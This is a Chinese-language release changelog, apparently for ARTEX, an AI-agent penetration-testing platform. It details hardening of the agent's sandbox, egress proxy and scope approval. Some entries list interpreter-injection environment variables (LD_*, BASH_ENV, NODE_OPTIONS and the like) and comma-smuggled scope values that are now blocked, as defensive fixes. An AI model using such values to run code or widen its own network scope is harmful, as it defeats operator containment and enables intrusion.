- **沙箱 Bash 可读取内置技能文件（#977）。** 在 `ARTEX_SANDBOX=required` 下，Bash 在按任务的 worker 中运行，而该 worker 没有 `/app/skills`，因此 Skill 工具通过其基础目录与 `${SKILL_DIR}` 指向的技能文件（技能的 `scripts/` 与 `references/`）在那里不存在。现在 worker 镜像把仓库的 `skills/` 以只读方式固化在 `/app/skills`（面板镜像的默认技能目录），因此这些文件在 worker 中存在。这仅覆盖内置技能：运行时通过面板创建或编辑的技能，以及非默认技能目录（`ARTEX_SKILL_DIR`、原生安装）对沙箱 Bash 不可见。需重建 worker 镜像才能生效。
- **runner、egress-proxy 与 mcp-rea 镜像可以重新构建。** 自管理网络保护（#1210）起 `sandbox/` 会导入 `internal/managementnet`，但 `Dockerfile.runner`、`Dockerfile.egress-proxy` 与 `Dockerfile.mcp-rea` 只把 `sandbox/` 及其命令复制进构建阶段，因此 `docker compose build artex-runner`、`--profile build-only build artex-egress-proxy` 与 `docker build -f Dockerfile.mcp-rea` 会以 `no required module provides package github.com/Autumn-27/artex/internal/managementnet` 失败，全新安装无法启动。现在三个 Dockerfile 都复制该包，并有测试检查这些镜像构建所需的每个模块包都被复制进其构建阶段。

- **范围批准横幅省略已被已批准网络覆盖的 IP 与 CIDR 行（#1283）。** 任务上已批准、未展开的 IP/CIDR 授权现在会隐藏完全包含在该网络内的待处理 IP/CIDR 行，与目标闸门和沙箱出网包含规则一致。精确的已批准键仍会为每种范围类型清除继承副本。域名行仍要求精确匹配，因为更宽的域名授权不会在任务资产读取路径中选择子域资产；公司快照不被视为覆盖；与 Kubernetes 后端默认拒绝前缀重叠的网络会 fail closed，且不覆盖其他任何横幅行。
- **流量捕获开启时会录制沙箱 worker 命令。** 在 `ARTEX_SANDBOX=required` 模式下，worker 的 `curl`、`python` 或 `nuclei` 会经任务出网代理直接转发到目标，从不经过录制代理，因此 worker 发出的任何内容都不会进入流量；面板还在 `SSL_CERT_FILE` 等 CA 变量中传入自己的 CA 路径，而该路径在 worker 中不存在。当捕获开启且在 runner 上设置 `ARTEX_CAPTURE_UPSTREAM`（compose 文件设置 `artex:8788` 并把面板接入新的内部 `capture-net`；任务的代理只在被链接时加入它，其子网在每个代理的 never 列表上；面板不加入 `egress-net`）时，出网代理先按任务范围与 never 列表检查每个请求并照旧记录，然后把被允许的请求带 `artex-capture` 标记交给录制代理。该标记携带录制代理启动时生成、由 runner 交给任务代理的捕获 token：链路只对该 token、在连接的第一个请求上打开，没有它的标记会被拒绝。对被标记的连接，录制代理自己不拨号任何目标：每个上游连接都回到同一出网代理的直接腿（`:3129`），由其在同一策略下检查、固定并拨号，并记录 `capture-` 条目，因此重定向或重绑定的名字仍会被拒绝。runner 把录制 CA（仅校验为 CA 证书）以只读方式挂载到 `/etc/artex-capture`，并把 CA 变量指向那里。捕获关闭或 `ARTEX_CAPTURE_UPSTREAM` 为空时，一切不变。SOCKS5 流量（包括 `nmap` 包装器）不被录制；Kubernetes 后端不变。
- **沙箱 required 模式下 WebFetch 与 http 工具可达录制代理。** 流量捕获开启且 `ARTEX_SANDBOX=required` 时，WebFetch 与设置了 `use_recording_proxy` 的 http 工具走 `127.0.0.1:8788` 上的录制代理，但沙箱拨号器把该代理当作目标来检查，因此每次调用都以 `egress denied: IP 127.0.0.1 is not in task scope CIDRs` 失败，除非把 loopback 加入任务范围。现在面板在启动时注册录制代理的地址，当该确切 `host:port` 是调用的代理时，沙箱拨号器把它作为代理跳打开。它会固定每个此类连接，因此录制代理把上游连接送到面板的一个 loopback 腿，在那里由任务出网策略解析、检查并拨号目标（设置全局代理时经全局出网代理）：在 URL 检查后重绑定到 loopback 或元数据地址的名字会被拒绝。其他一切不变：目标 URL 与每个重定向跳仍在向代理请求之前按任务出网策略检查，另一个 loopback 地址或端口、代理的名字而非地址、工具自己的代理与全局代理仍作为目标检查，重定向到录制代理本身会被拒绝。共享浏览器不受影响：Chromium 自己拨号其代理，面板检查每个导航 URL。
- **批准智能体请求的主机会用一次授权清除未批准范围横幅（#1139、#1203）。** `ip` 范围行把其地址存为主机网络（`a.b.c.d/32`、`v6/128`），而横幅把该值回传；`POST /api/tasks/{id}/scope` 把任何带掩码的值归为 `kind=cidr`，因此批准创建了一个已批准的 `cidr` 孪生行，而 `ip` 行仍处于待处理。现在主机前缀（仅 IPv4 `/32` 或 IPv6 `/128`）无论由哪种类型存储都按裸 `ip` 批准，因此自有任务智能体的 `ip` 行被提升（继承行则在查看任务上获得授权），同一主机的 `ip` 与 `cidr` 行合并为一个待处理条目，**全部批准** 每个主机只创建一次授权而非两次。横幅与概览表单都会在写入前重读任务范围：概览添加使用同一规范形式，并复用等价的已批准、未展开的自有任务主机行（包括 `cidr` `/32` 孪生行），横幅跳过其他写入方已批准的主机（若该读取失败则中止批准，而不是按陈旧快照写入，并在所选条目已无待处理时给出提示），因此一次批准更新一次授权而非再创建一次；待处理或已展开的行不会从陈旧快照复用；等价的前缀写法如 `/032` 与 `/0128`，以及等价的 IPv6 地址写法如 `2001:0db8::1` 与 `2001:db8::1`，被视为同一主机。IPv4 映射的 IPv6 主机（`::ffff:0:0/96`）保留其 `cidr` `/128` 写法，因为服务器会把裸地址重建为无效的 `/32`，PostgreSQL 会拒绝。已作为 `cidr` 孪生行存储的批准在冷加载时会从横幅中隐藏待处理的 `ip` 行但不清除存储，因此若已批准的孪生行被删除，它可能重新出现。存储的行不做迁移；更宽的网络、IPv6 `/32` 网络、其他主机或另一任务上的授权仍保持待处理，格式错误的主机前缀保持不变交由服务器拒绝。
- 规划器现在每轮都能看到沙箱出网代理拒绝的主机，并标注为现已批准、无 DNS 地址或未批准，因此在范围被批准之前被拒的主机会被重试，而不是被报告为不可达；规划器与 network_access 工具也会说明沙箱中 DNS 工具返回的 SERVFAIL 不等于记录缺失。被拒且不是主机名的目的地（worker 决定向代理请求什么）不显示，而当任务代理被给定的范围覆盖某主机时（已批准范围行与启用的允许规则），该主机被标注为现已批准，代理 never 列表上的地址永远不会。
- 沙箱出网代理不再把范围内但无法解析的主机报告为范围拒绝：它回答 502（SOCKS host unreachable）并附 TARGET_RESOLVE_FAILED，记录新的决策 resolve_failed，不可达的上游返回 502 而非 403。
- **沙箱任务中的 Nmap TCP connect 扫描经任务代理到达已批准目标（#1060）。** worker 没有默认路由，原版 nmap 忽略 `ALL_PROXY`，因此 `nmap -sT` 把已批准目标的开放端口报告为 `filtered (net-unreach)`。现在 worker 镜像把 TCP connect 扫描以 `nmap`（`cmd/artex-nmap`）放入 PATH，每个连接都经任务的 SOCKS5 代理建立，因此代理的范围、never 列表与审计日志仍决定每个连接。只有当代理建立了连接时端口才被报告为 `open`；其他任何端口，以及没有可用代理的扫描，都报告为不确定，绝不报告为 closed 或 filtered。Raw SYN、UDP 与 ICMP 模式被拒绝，不支持 `-sV` 与 `-sC`，单次运行上限为 1024 个连接与 5 分钟。需重建 worker 镜像。
- **Docker 下载会重试瞬时失败。** Dockerfile 中对侦察工具发布包与 Node 的校验和验证下载现在在任何错误时最多重试五次，因此短暂的网络或 DNS 抖动不再使整个镜像构建失败。校验和验证不变。
- **沙箱模式下向智能体显示容器工作目录。** 在 `ARTEX_SANDBOX=required` 模式下，提示词给出的是面板宿主机路径 `/app/data/tasks` 之下，因此使用绝对路径的脚本会写入只读的 `/app` 并丢失捕获的响应。现在提示词给出 worker 路径（`/workspace/...`），并告知智能体在 shell 与文件工具中使用相对路径。
- **required 模式下发现复测获得独立沙箱**（与 #805 相关）：第一个复测轮使用自己的 worker 与工作区，由 Bash 与文件工具共享，且只继承源任务的运维批准出网范围。完成、失败与取消会移除 worker、代理与网络，同时保留证据文件。关闭会等待会话清理。独立 chat 与封存复测的后续讨论仍无执行上下文。
- **Kubernetes 任务的 IPv6 范围不再通过 NAT64 到达被拒的 IPv4 网段。** NAT64 网关把 `64:ff9b::a.b.c.d` 连接到 `a.b.c.d`，因此覆盖 `64:ff9b::/96` 的范围可以到达 loopback、私有网段与集群自身网段；此前不可达列表只含链路本地的 NAT64 形式。现在它包含代理 pod 在没有范围时无法到达的每个 IPv4 网段的 NAT64 形式（私有、loopback、链路本地、元数据、组播与保留网段，`ARTEX_KUBE_PROXY_DENIED_CIDRS`，集群 CIDR 与 API 服务器），由该列表派生：`127.0.0.0/8` 对应 `64:ff9b::7f00:0/104`。NetworkPolicy 把它们从包含它们的每个 IPv6 范围块中排除，并丢弃完全落在其中的块，代理也拒绝它们。
- **含 `::ffff:0:0/96` 的 IPv6 范围的 Kubernetes 任务可运行**，例如 `::/0`、`::/1` 或 `::/8`。代理 NetworkPolicy 曾把 IPv4 映射网段 `::ffff:0:0/96` 列为该块的 except，而 API 服务器会拒绝它，因此该任务的每次 exec 都失败。现在不再添加该映射网段；映射地址以 IPv4 离开 pod，适用 IPv4 规则，代理按 IPv4 检查它们。
- **目标分解器缓存其系统提示词**：`DecomposeGoalsWithProvider` 构建会话时未设置 `DynamicBoundary`，而 Norma 把 0 读作"无缓存断点"，因此目标分解的每一轮都在 Anthropic 配置上不带缓存地重发其工具与系统提示词。现在它设为 1，与 #836 给其他无全局 MCP 工具的智能体的断点一致。
- **exec 请求不能再设置 worker 的代理、`PATH` 或解释器启动变量，或夹带范围条目。** runner 此前接受 exec 请求中任何非密钥的环境变量名。现在它以 400 拒绝代理变量（任意大小写）、`PATH`、`LD_*`，以及让 shell 或解释器运行额外代码的变量（`BASH_ENV`、`ENV`、`SHELLOPTS`、`PS4`、`NODE_OPTIONS`、`PERL5OPT`、`PYTHONSTARTUP` 及类似项）；面板在转发的 env 中丢弃它们。范围条目逐条检查并以规范形式传递：不是有效域名、前缀或地址的条目，或带 zone 的 IPv6 地址，会被丢弃并连同任务记录日志，绝不在逗号处切分，因此 `1.2.3.4/32,10.0.0.0/8` 或 `fe80::1%x,0.0.0.0/0` 不能再加入无人批准的范围。范围列表各上限为 8,192 个条目与 120 KiB。
- **Docker 更新再次复用运行时镜像层**：运行阶段在其第一个 `RUN` 之前声明了 `ARTEX_VERSION` 与 `ARTEX_REVISION`，而声明的构建参数是其后每个 `RUN` 缓存键的一部分。`update.sh` 把新 commit 写进 `.env`，因此每次更新都会重装 apt 包、bbot、Playwright 及该阶段其余部分（每次更新 6 到 11 分钟），并在构建缓存中多留一份约 8 GB 的层。现在这些参数与使用它们的 `LABEL` 移到了阶段末尾。Go、Next.js 与 npm 缓存也作为 BuildKit 缓存挂载在构建之间保留，因此代码改动只重编译改动部分：一次更新重建降到远低于一分钟。
- **退出码 124 的命令不再移除 Docker worker。** runner 此前把每个退出码 124 当作自身的超时并移除任务的 worker 容器，这也停掉了任务的后台作业。像 `timeout 5 curl ...` 这样的命令本身就会以 124 退出。现在只有当命令至少运行了 `timeout_ms` 时，124 才计为 runner 超时。
- **`exact_ip` 任务允许规则会授予沙箱出网**：出网允许列表读取的是 `kind` 为 `ip` 的任务允许规则，而规则表从不存储该类型，因此 `exact_ip` 允许规则什么也没授予。范围为单个私有地址（`10.0.0.5`）的任务无法从沙箱到达它，无论直接访问还是通过只解析到它的名字。现在 `exact_ip` 允许规则像 `cidr` 允许规则一样以主机前缀加入允许的 CIDR。
- **资产拦截规则拒绝格式错误的域名模式。** `exact_domain` 与 `domain_suffix` 模式（全局规则、任务规则、任务创建与任务模板）在以下情况现在返回 400：含空白或控制字符；空标签（`a..example.com`、前导点，或不止一个尾随点：`example.com..` 过去被存成 `example.com.`，这是原始消费方匹配不到的形式）；单个标签（`com`，`domain_suffix` 也拒绝，因此覆盖整个 TLD 的规则超出范围）；URL 或通配符字符（`*`、`/`、`:`；`exact_domain` 过去接受 `https://example.com` 或 `*.example.com` 却永不匹配）；IP 字面量或全数字的最后标签（`192.0.2.1`、`127.1`；请使用 `exact_ip` 或 `cidr`）；或 IDNA 配置拒绝的非 ASCII 或 `xn--` 标签（`_bücher.example`），它没有唯一的规范写法。`fuzzy_domain` 模式拒绝空白、控制字符与双点（包括规范化后的表意句点与全角句点），并保留前导与尾随点及单个标签（`.gov.cn`）。有效域名与以前完全一样存储，匹配器仍宽松地规范化目标。已有行不迁移。拦截层现在对目标名使用 `idna.Lookup`，即规则所用的配置；此前的配置选项相同，因此目标规范化不变，只是其注释错误地声称接受下划线标签：两个配置都拒绝它们，此类名字按书写形式小写比较。
- **关闭任务的目标闸门会释放其等待中的审批**：等待器在 2 秒轮询中观察实时标志，关闭打开的请求，使迟到的点击不能再固定目标，并让普通的受目标闸门约束的调用像在无闸门任务上那样继续；若某调用的规则或评审批准已合并进该请求，则告知其重试，因为该批准并未给出。切换之后点击的批准（在关闭之前，或在另一实例上）在任务行锁下被拒绝并记录为无审批人的系统拒绝；decide API 返回 409（#804）。
- **`GET /api/tasks/{id}/scope` 报告范围批准**：其背后的查询未选取 `approved_by_operator` 或 `expanded`，因此每行都返回 `approved_by_operator: false` 与 `expanded: false`，包括授予沙箱出网的运维批准行。现在这些行按存储内容携带两列，任务自身范围与其源任务范围均如此。
- **OpenAI Responses 格式不再默认使用 `gpt-5`**：OpenAI 于 2026-12-11 关闭 `gpt-5`，并将 `gpt-6.2-sol` 列为替代，因此未设 `ARTEX_LLM_MODEL` 的 `ARTEX_LLM_PROVIDER=openai-responses`（或通过 API 保存但未指定模型的配置）届时会开始失败。默认值现为 `gpt-6.2-sol`；配置中或 `ARTEX_LLM_MODEL` 里设置的模型保持原样。通过 `ARTEX_LLM_BASE_URL` 设置且不提供 `gpt-6.2-sol` 的网关需要显式设置 `ARTEX_LLM_MODEL`。
- **`start.sh` 在崩溃退避期间停止**：在 supervisor 重启前休眠时到达的 SIGTERM 或 SIGINT 只在休眠结束后才被处理，随后循环又启动了 `artex` 并等待它，因此 `docker stop` 等完宽限期并对刚启动的服务器发出 SIGKILL。现在退避休眠可被中断，且循环在每次启动前检查待处理的停止。`scripts/test-start-sh.sh` 在 CI 中覆盖它。
- **暂停的任务不再超时**：任务暂停期间截止时间协调器仍在计时，因此暂停超过截止时间（或重启后以暂停状态恢复）的任务会跑最后一轮规划器，并在能被恢复之前被置为 `timeout`，且恢复后引擎仍使用暂停前缓存的截止时间。现在协调器在任务暂停时等待，恢复时刷新缓存的截止时间并把暂停时长补回（#1）。
- **空的沙箱出网警告每次任务启动只写一次。** 在 `ARTEX_SANDBOX=required` 模式下，#833 为范围行不授予任何出网的任务新增的警告，曾在每次 `Engine.Run` 调用时作为活动和日志行重复追加。引擎会对已在运行的任务再次调用 `Run`（恢复、意图重跑、发现跟进、目标分解、活动任务端点），因此活动流被副本填满。现在该检查只在任务真正启动时运行。
- **Chat 机器人命令接受换行或制表符后的参数。** `parseCommand` 只在空格处分割命令与参数，因此 `/task` 后跟换行和 `42` 得到"Unknown command"，`/task@bot` 后跟换行和 `42` 被当成发给另一个机器人而忽略。现在它在第一个空白字符处分割。
- **略小于 1 MB 或 1 GB 的文件大小不再显示为"1024.0 KB"或"1024.0 MB"。** `formatBytes` 此前仅从 1024 进位到下一单位，而一位小数值从 1023.95 起就向上舍入为"1024.0"，因此 1,048,575 字节显示为"1024.0 KB"。现在它从 1023.95 进位，与 `formatTokens` 处理"1000k"的方式一致。
- **重定向任务只改写旧主机，不改写包含它的更长主机。** `RetargetTask` 此前替换目标、未关闭目标节点与约束中旧主机的每一处不区分大小写出现，因此重定向 `10.0.0.1` 也把 `10.0.0.10` 变成 `10.0.0.50`，`example.com` 改写了 `notexample.com` 与 `example.com.evil.net`。现在只有当匹配不构成更长主机名或地址的一部分时才被替换；`api.example.com` 等子域仍跟随新主机。`[Target: ...]` 后缀也按完整主机判定，因此点名 `10.0.0.10` 的目标在新目标为 `10.0.0.1` 时会获得它。
- **源码构建说明现在会构建按任务的沙箱镜像。** `artex-worker` 与 `artex-egress-proxy` 是 `docker-compose.yml` 中仅用于构建的服务——runner 通过 Docker socket 为每个任务各实例化一个容器——而单纯 `docker compose up -d --build` 不会选中它们，因此按 README 快速开始、README 与 INSTALL.md 的 Option 2、Docker Desktop 说明、`docs/OPS.md` 或手动更新说明安装的人会得到一个看似健康的栈，其第一个任务以 `No such image: artex-egress-proxy:local` 失败并因沙箱不可用而暂停（#900；也是 #981 背后的全新安装复现）。`install.sh` 与 `update.sh` 本已构建这三个镜像；现在每条文档化的手动路径都在 `docker compose up -d` 之前给出同样两条构建命令（`docker compose build artex artex-runner`，然后 `docker compose --profile build-only build artex-worker artex-egress-proxy`），README 对 `./update.sh` 的描述与脚本实际运行的一致，`docs/install-video-script.md` 记录了修正后的命令。
- **worker 重复同一确定性失败的工具调用会暂停意图以等待运维输入（#894）。** 轮询循环与恒定响应守卫此前只在成功结果上触发，因此不断用相同输入调用同一工具并得到相同错误的 worker——例如覆盖工具在无目标意图上回答 `record_coverage requires a task context`——可能每轮重试直到运行达到轮次上限，白烧 token 而无进展。失败循环守卫现在监视共享捕获路径中的 worker 运行：按（工具、输入、错误）签名统计错误结果，规范化输入 JSON 使格式差异视为同一调用，并在比较输出前剥离每次调用的 `UNTRUSTED_OUTPUT` nonce；意图预算耗尽后取代被拒工具调用的预算收尾拒绝不计入，因此耗尽的意图正常结束而不是因自身的拒绝而暂停。同一失败第三次出现后，运行以 `ErrFailLoopDetected` 取消，引擎把意图置为暂停并发布指明该工具的 `OPERATOR INPUT REQUESTED` 活动，运维可回复指导，意图从其会话记录继续。同一调用之后的成功会清除其失败计数，因此偶发失败不会累积成暂停。
- **任务出网卡片不再静默截断、冲突行键，或返回原始数据库错误（#1066）。** 该卡片渲染按任务审计尾部最新的十条代理决策，但其"Older entries are not shown."提示只与后端的 `entries_truncated` 标志（超过 100 条或 256 KiB 时设置）绑定，因此在 11 到 100 条之间时卡片自身的上限隐藏了行却不提示。现在只要有任何内容被隐藏，无论因后端标志还是卡片上限，都会显示该提示。每行的 React key 由时间戳、主机、端口、协议与字节数构成，因此同一时间戳下两个相同的命中会冲突；现在行的位置成为 key 的一部分。此外，任务范围读取失败时曾把原始错误文本（含 Postgres 消息）作为 `scope_error` 返回浏览器；现在服务器记录日志，卡片显示通用文案。
- **#1006 评审的 Helm chart 后续修正：空端口列表、CIDR 主机位、worker CPU 限制与 init 容器链接。** 任务 NetworkPolicy 的准入策略要求它检查的每个端口列表非空，正如它对 peer 列表已有的要求：空列表允许所有端口，且 `all()` 对它为真（API 服务器目前不会把空列表放进对象，因此该检查不再依赖这一点）。`sandbox.clusterCIDRs` 或 `networkPolicy.apiServerCIDRs` 中超出前缀长度仍有置位的条目，例如 `10.42.0.5/16`，在渲染时被拒绝：后端与准入策略把它读作 `10.42.0.0/16`，而 chart 自己的 NetworkPolicy 按书写原样携带它，从 Kubernetes 1.36 起（`StrictIPCIDRValidation`）API 服务器会拒绝。`sandbox.worker.cpuLimit` 必须至少是 worker 的 100m request，以整数毫核或以最多三位小数的核心表示：`0`、`1.5m` 与 `50m` 曾被渲染出来，而 API 服务器会拒绝 request 高于 limit 的 pod。零内存限制或零卷大小也被拒绝。面板的 init 容器用 `cp --remove-destination` 复制镜像的技能，并用 `chown -h` 更改属主：pod 的 init 容器再次运行时 skills emptyDir 会保留其内容，而镜像的 GNU coreutils 中 `cp -Rp` 会顺着留存的链接写入它指向的文件；目前面板中没有任何东西创建此类链接。runner 的 init 容器用 `chown -h` 更改 `tasks/` 与 `egress-audit/` 的属主，因此 `chown` 不再顺着检查后被换入的链接（`mkdir -p` 与 `chmod` 仍然会）。内存限制未与 worker 的 128Mi request 做检查。`TestKubeChartRefuses` 与 `TestKubeChartGuards` 覆盖这四点。

### 移除

- **实验性 `php2shell` 研究技能被移除。** 它在导出中被忽略，从未进入发布归档，其内置的漏洞利用 PoC 也未随 Docker 镜像发布，因此该技能在那里不可用。三个 PoC 文件是漏洞利用代码：它们会触发 Windows Defender，并导致每次检出都有人重复报告仓库为木马，而该技能的分析保留在 git 历史中，上游 PoC 仍可在 `ikow/php2shell-poc` 获取用于实验环境。

## [0.7.1] - 2026-12-01

### 安全

- **按任务的执行沙箱成为默认。** `Bash`、自定义命令与脚本工具在由 `artex-runner` 创建的一次性 `artex-worker` 容器中运行，绝不在面板容器中。required 模式下 stdio MCP 服务器不在面板启动；HTTP 与 SSE MCP 客户端保留既有检查。worker 具有 uid/gid 10001、只读 rootfs、`cap-drop ALL`、不挂载密钥或数据库、仅挂载其任务工作区，且仅接入一个内部任务网络。按任务的 `artex-egress-proxy` 执行默认拒绝的域名与 CIDR 允许列表，带 DNS 固定、HTTP/HTTPS CONNECT 与 SOCKS5，除非明确批准否则阻断 IMDS、RFC1918、loopback、链路本地与 IPv6，并把审计日志写在 worker 工作区之外。runner 与三个镜像都属于 `docker-compose.yml`、`docker-compose.ghcr.yml`、`install.sh` 与 `update.sh`；发布在面板之外同时发布 runner、worker 与 egress-proxy 镜像。`ARTEX_SANDBOX=off` 是显式、醒目的降级模式。
- **沙箱出网允许列表归运维所有，智能体不可写。** 迁移 `0023_task_scope_operator_approval.sql` 增加 `task_scope.approved_by_operator`。只有运维批准的行（任务范围界面、运维选择的公司、运维重定向）授予出网；`add_task_scope`、`insert_assets`、智能体生成的公司范围与展开行仅为覆盖用途。`WebFetch` 与共享浏览器使用同一策略。既有 `source='manual'` 行被回填；目标派生的（`source='agent'`）与自动（`source='auto'`）范围必须在任务范围中重新批准一次。目标闸门批准只清除工具调用闸门，拒绝消息会说明这一点。
- **启动是 fail-closed 的，且强制执行密钥权限。** 除非显式设置 `ARTEX_ALLOW_UNISOLATED=1`，隔离自检在所有平台上都会停止服务器。启动时密钥目录被收紧为 0700，既有密钥文件为 0600，因此宿主机绑定挂载无法掩盖镜像权限。
- **密钥轮换是原子的。** `db.RotateSecretKey`、`artex -rotate-secrets` 与 `scripts/rotate-secrets.sh` 在一个事务中重新加密每个密封的数据库值并提升 `auth.password_version`，然后才把新密钥就位。既有会话失效。
- **目标闸门回填与真正的开关。** 迁移 `0022_target_gate_backfill.sql` 在未选择退出的活动受范围约束任务上启用闸门，并以 `tasks.target_gate_opt_out` 表示显式退出。`Engine.Pause` 与 `Engine.BeginDelete` 设置 `PR_SET_CHILD_SUBREAPER` 并从 `/proc` 终止执行器 UID 或任务后代；沙箱终止扫描 `/proc` 查找 uid 10001，从不信任智能体可写状态，并提供移除容器作为兜底。
- **面板在沙箱模式下不启动 stdio MCP 服务器。** 发现、启动时自动发现、运维刷新路径以及 Auto 智能体的 `create_mcp` / `update_mcp` 工具在 `ARTEX_SANDBOX=required` 时拒绝 stdio 传输；智能体创建的 stdio MCP 无法在下次重启时于面板启动。HTTP 与 SSE MCP 客户端不变。这封闭了面板侧剩余的本地执行路径。
- **Chat 桥批准按钮会重新检查权限。** 批次排队期间被移除的成员、被取消列出的 chat 或已禁用的桥，都不能再消耗有效按钮。处理器重新读取桥，权限或启用状态变化时拒绝，消耗语句要求当前的 `config_version`。由 @jamesKhor 私下报告。

### 破坏性变更

- **默认 `ARTEX_SANDBOX=required`。** 若 `artex-runner` 不可用，ARTEX 拒绝启动任务并暂停运行中的任务，没有本地回退。`ARTEX_SANDBOX=off` 是显式降级模式，会把 `sandbox=off` 写入每个任务事件日志。runner 需要访问 Docker socket；`install.sh` 与 `update.sh` 生成 `ARTEX_RUNNER_TOKEN` 并构建 runner、worker 与 egress-proxy 镜像。GHCR 用户从同一发布标签拉取沙箱配置档。
- **既有任务范围需要一次重新批准。** 运维输入的 `source='manual'` 范围由迁移 0023 回填。目标派生与自动发现的范围仍仅用于覆盖，必须在任务范围中重新批准一次后才会授予沙箱出网。

### 致谢

执行范围缺口及其补救在 2026 年 11 月的公开说明之前就在公开渠道被跟踪：#421 与 #423 由 @youssefmedhatl 提出，#554、#555 与 #553 由 @renaesop 提出，#421 中双事实来源的分析由 @Dukotah 完成。Chat 桥的安全公告由 @jamesKhor 报告。公开说明由 Kevin Joensen 撰写。感谢。

公告批次还感谢 @p80n-sec、@xfscott、@msegoviag、@Coff0xc、@dhanunjayavuppala、@Mrs-Skelli、@chaitanya0305、@kasparovabi、@LarryStewart2022、@Dev-next-gen、@neoneye、@RIPRODUCTIONS、@ldevbr 与 @mkilijanek 的报告，以及 @brixtonpham 的运行预算修复。

### 新增

- **最后四个 `src/lib` 测试文件在 CI 中运行**：`activity-merge`、`chat-mentions`、`format` 与 `http-href` 早已存在且通过，但没有任何 `package.json` 脚本点名它们，而 `web` 作业按名字运行脚本，因此它们的 15 项断言无法让构建失败。现在 `test:activity-merge`、`test:chat-mentions`、`test:format` 与 `test:http-href` 符合既有的每文件一脚本形态并在 `web` 作业中运行；`http-href` 是在 `javascript:`、`data:` 与 `vbscript:` URL 进入 href 之前拒绝它们的守卫（#678）。
- **LLM 配置表单中的自定义 OpenAI 兼容预设**（#677）：格式选择器提供"Custom OpenAI-compatible"，它选中既有的 `openai` 格式，并显示预期的 base URL 形态（`https://<host>/v1`）与一行提示。它仅涉及界面：无厂商主机、无 schema 变更、不预填任何内容，因此空的 base URL 保留文档化的公共回退。配置文件重新打开时会从已保存的 base URL 重新推导该预设，测试固定了 base URL 的规范化（裸 `/v1`、尾随斜杠、粘贴的 `/chat/completions`、空白、路径前缀、host:port）。
- **绑定挂载的可选 SELinux overlay**：`docker-compose.selinux.yml` 为启用 SELinux 强制的宿主机在 `./data`、`./keys` 与 `./skills` 上叠加私有 `:Z` 标签。基础文件保留无标签挂载，因此该 overlay 是可选的，共享的 `:z` 标签绝不会让另一个容器读取加密密钥（#632）。
- **控制台视图间的浏览器前进与后退**（#641）：页面导航体现在查询参数中（`tab`、`view`、`c`、`path` 以及检查器记录参数），因此用户操作会压入一条历史记录，后退与前进可恢复视图。原生 history API 与 Next 路由器集成，稳定的服务器快照保持静态导出可用。检查器载荷保存在内存中，绝不写入 URL 或浏览器存储。`npm run test:navigation` 覆盖历史逻辑，现已在 CI 中运行。
- **通过 chat 桥远程批准**（#642）：已桥接的 chat 现在可以用一次性按钮承载运维批准，而不必等待控制台。nonce 以 SHA-256 哈希存于新增的 `chat_bridge_approvals` 表（迁移 0019），按钮被原子消耗，因此双击不会批准两次，群聊只能看到自己桥的批准。
- **Chat 桥文本摘录是可选的**（#642）：迁移 0018 增加 `share_text`，默认 false，因此除非运维开启，桥不再转发捕获的文本。`SafeText` 还剥离更多密钥形态，包括带引号的 `curl -u` 凭据，出站路径在投递前会重新检查提问者仍是成员。
- **篡改钩子测试在 CI 中运行**：`web` 作业现在运行 `npm run test:tamper-hooks`。该套件早已作为脚本存在，但没有任何工作流调用它，因此篡改钩子编辑器的载荷与校验处理中的回归可能合入而不使检查失败。
- **带实时视图与接管的可选共享浏览器**：默认禁用（`-shared-browser` 或 `ARTEX_SHARED_BROWSER=true` 开启）。启用后，ARTEX 在 `<data>/browser-profiles/<scope>` 下以按任务/按会话隔离的配置档启动 Chromium，并通过经过认证的服务器自有 CDP 代理桥接 Playwright MCP（在 Unix 上使用 `--remote-debugging-pipe`，使 Chromium 不向智能体的 `Bash` 暴露未认证的 DevTools TCP 端口）。**功能 → 浏览器** 实时显示标签页，并允许运维接管处理验证码/2FA/登录，运维锁具有可配置超时（`-shared-browser-lock-timeout` / `ARTEX_SHARED_BROWSER_LOCK_TIMEOUT`，默认 `15m`）。开启流量捕获时，Chromium 只信任录制代理 CA 的 SPKI 固定（`--ignore-certificate-errors-spki-list`），而不是全局关闭 TLS 验证，且不使用任何反爬隐身标志（`AutomationControlled` 或 `HeadlessChrome` UA 改写）。
- **为智能体脚本预装的 Python 包**：`requests`、`beautifulsoup4`、`lxml`、`urllib3`、`pyyaml`、`jinja2`、`colorama` 与 `tqdm` 以固定版本预装在运行时镜像中，因此智能体生成的脚本无需运行时 pip 下载即可运行。

- **渗透测试知识包**：规划器与 worker 可调用只读的 `knowledge_lookup` 工具，按 id 或关键词解析 MITRE ATT&CK 技术、OWASP WSTG 测试或 CWE 弱点，并在发现与事实中引用该 id。该包由 `scripts/knowledge/build.py` 从官方来源生成，记录来源 URL、许可证、检索日期与来源 SHA-256，其自身许可证保存在 `knowledge/NOTICE` 与 `knowledge/licenses`，并嵌入二进制，因此运行时无需网络。描述长度受限，每条带规范 URL（#521）。
- **设置对话框中的 LLM 配置价格**（#70 的后续）：配置对话框有四个成本台账价格输入（每百万 token 的欧元价），配置列表会返回它们。此前价格只能通过 API 设置，而从界面保存配置会把它们重置为零，因为对话框从不发送它们。负价格按未设置存储，未包含价格的 API 保存保留已存值。
- **资产范围中的通配符域名**：像 `*.example.com` 这样（漏洞赏金计划书写域名及其子域的方式）的范围行可在公司与任务资产范围中接受，并存为 `example.com` 域名规则，该规则已覆盖其子域。URL 形式（`https://*.example.com/`）也可用。通配符只在可注册域名上接受：`*.api.example.com`、`*.co.uk` 与 `*.<IP>` 仍被拒绝，因为没有规则只覆盖某个子域的子域（#519）。
- **流查看器方向过滤**（#380 的后续）：流量详情的 Stream 标签可显示所有消息、客户端到服务器消息或服务器到客户端消息。分页与刷新保持所选方向，更改过滤器重置列表，打开另一个交换会把方向重置为全部。记录限制警告仍可见，但不计入显示的消息数。
- **每个响应上的安全响应头**：`X-Content-Type-Options: nosniff`、同源 referrer 策略、`X-Frame-Options: SAMEORIGIN` 与 `frame-ancestors 'self'` CSP 现在由包住整个处理器树的一个包装器设置，因此 JSON API 也带有它们；此前只有控制台路由有。控制台文档额外获得 `Permissions-Policy` 与 COOP/CORP。`Strict-Transport-Security` 仅在请求已知为 HTTPS 时发送：直接经 TLS，或经 `ARTEX_TRUSTED_PROXIES` 中对端的 `X-Forwarded-Proto: https`，因此直接客户端无法自行声称 HTTPS。README 的反向代理配方现在以 80 到 443 重定向开头。
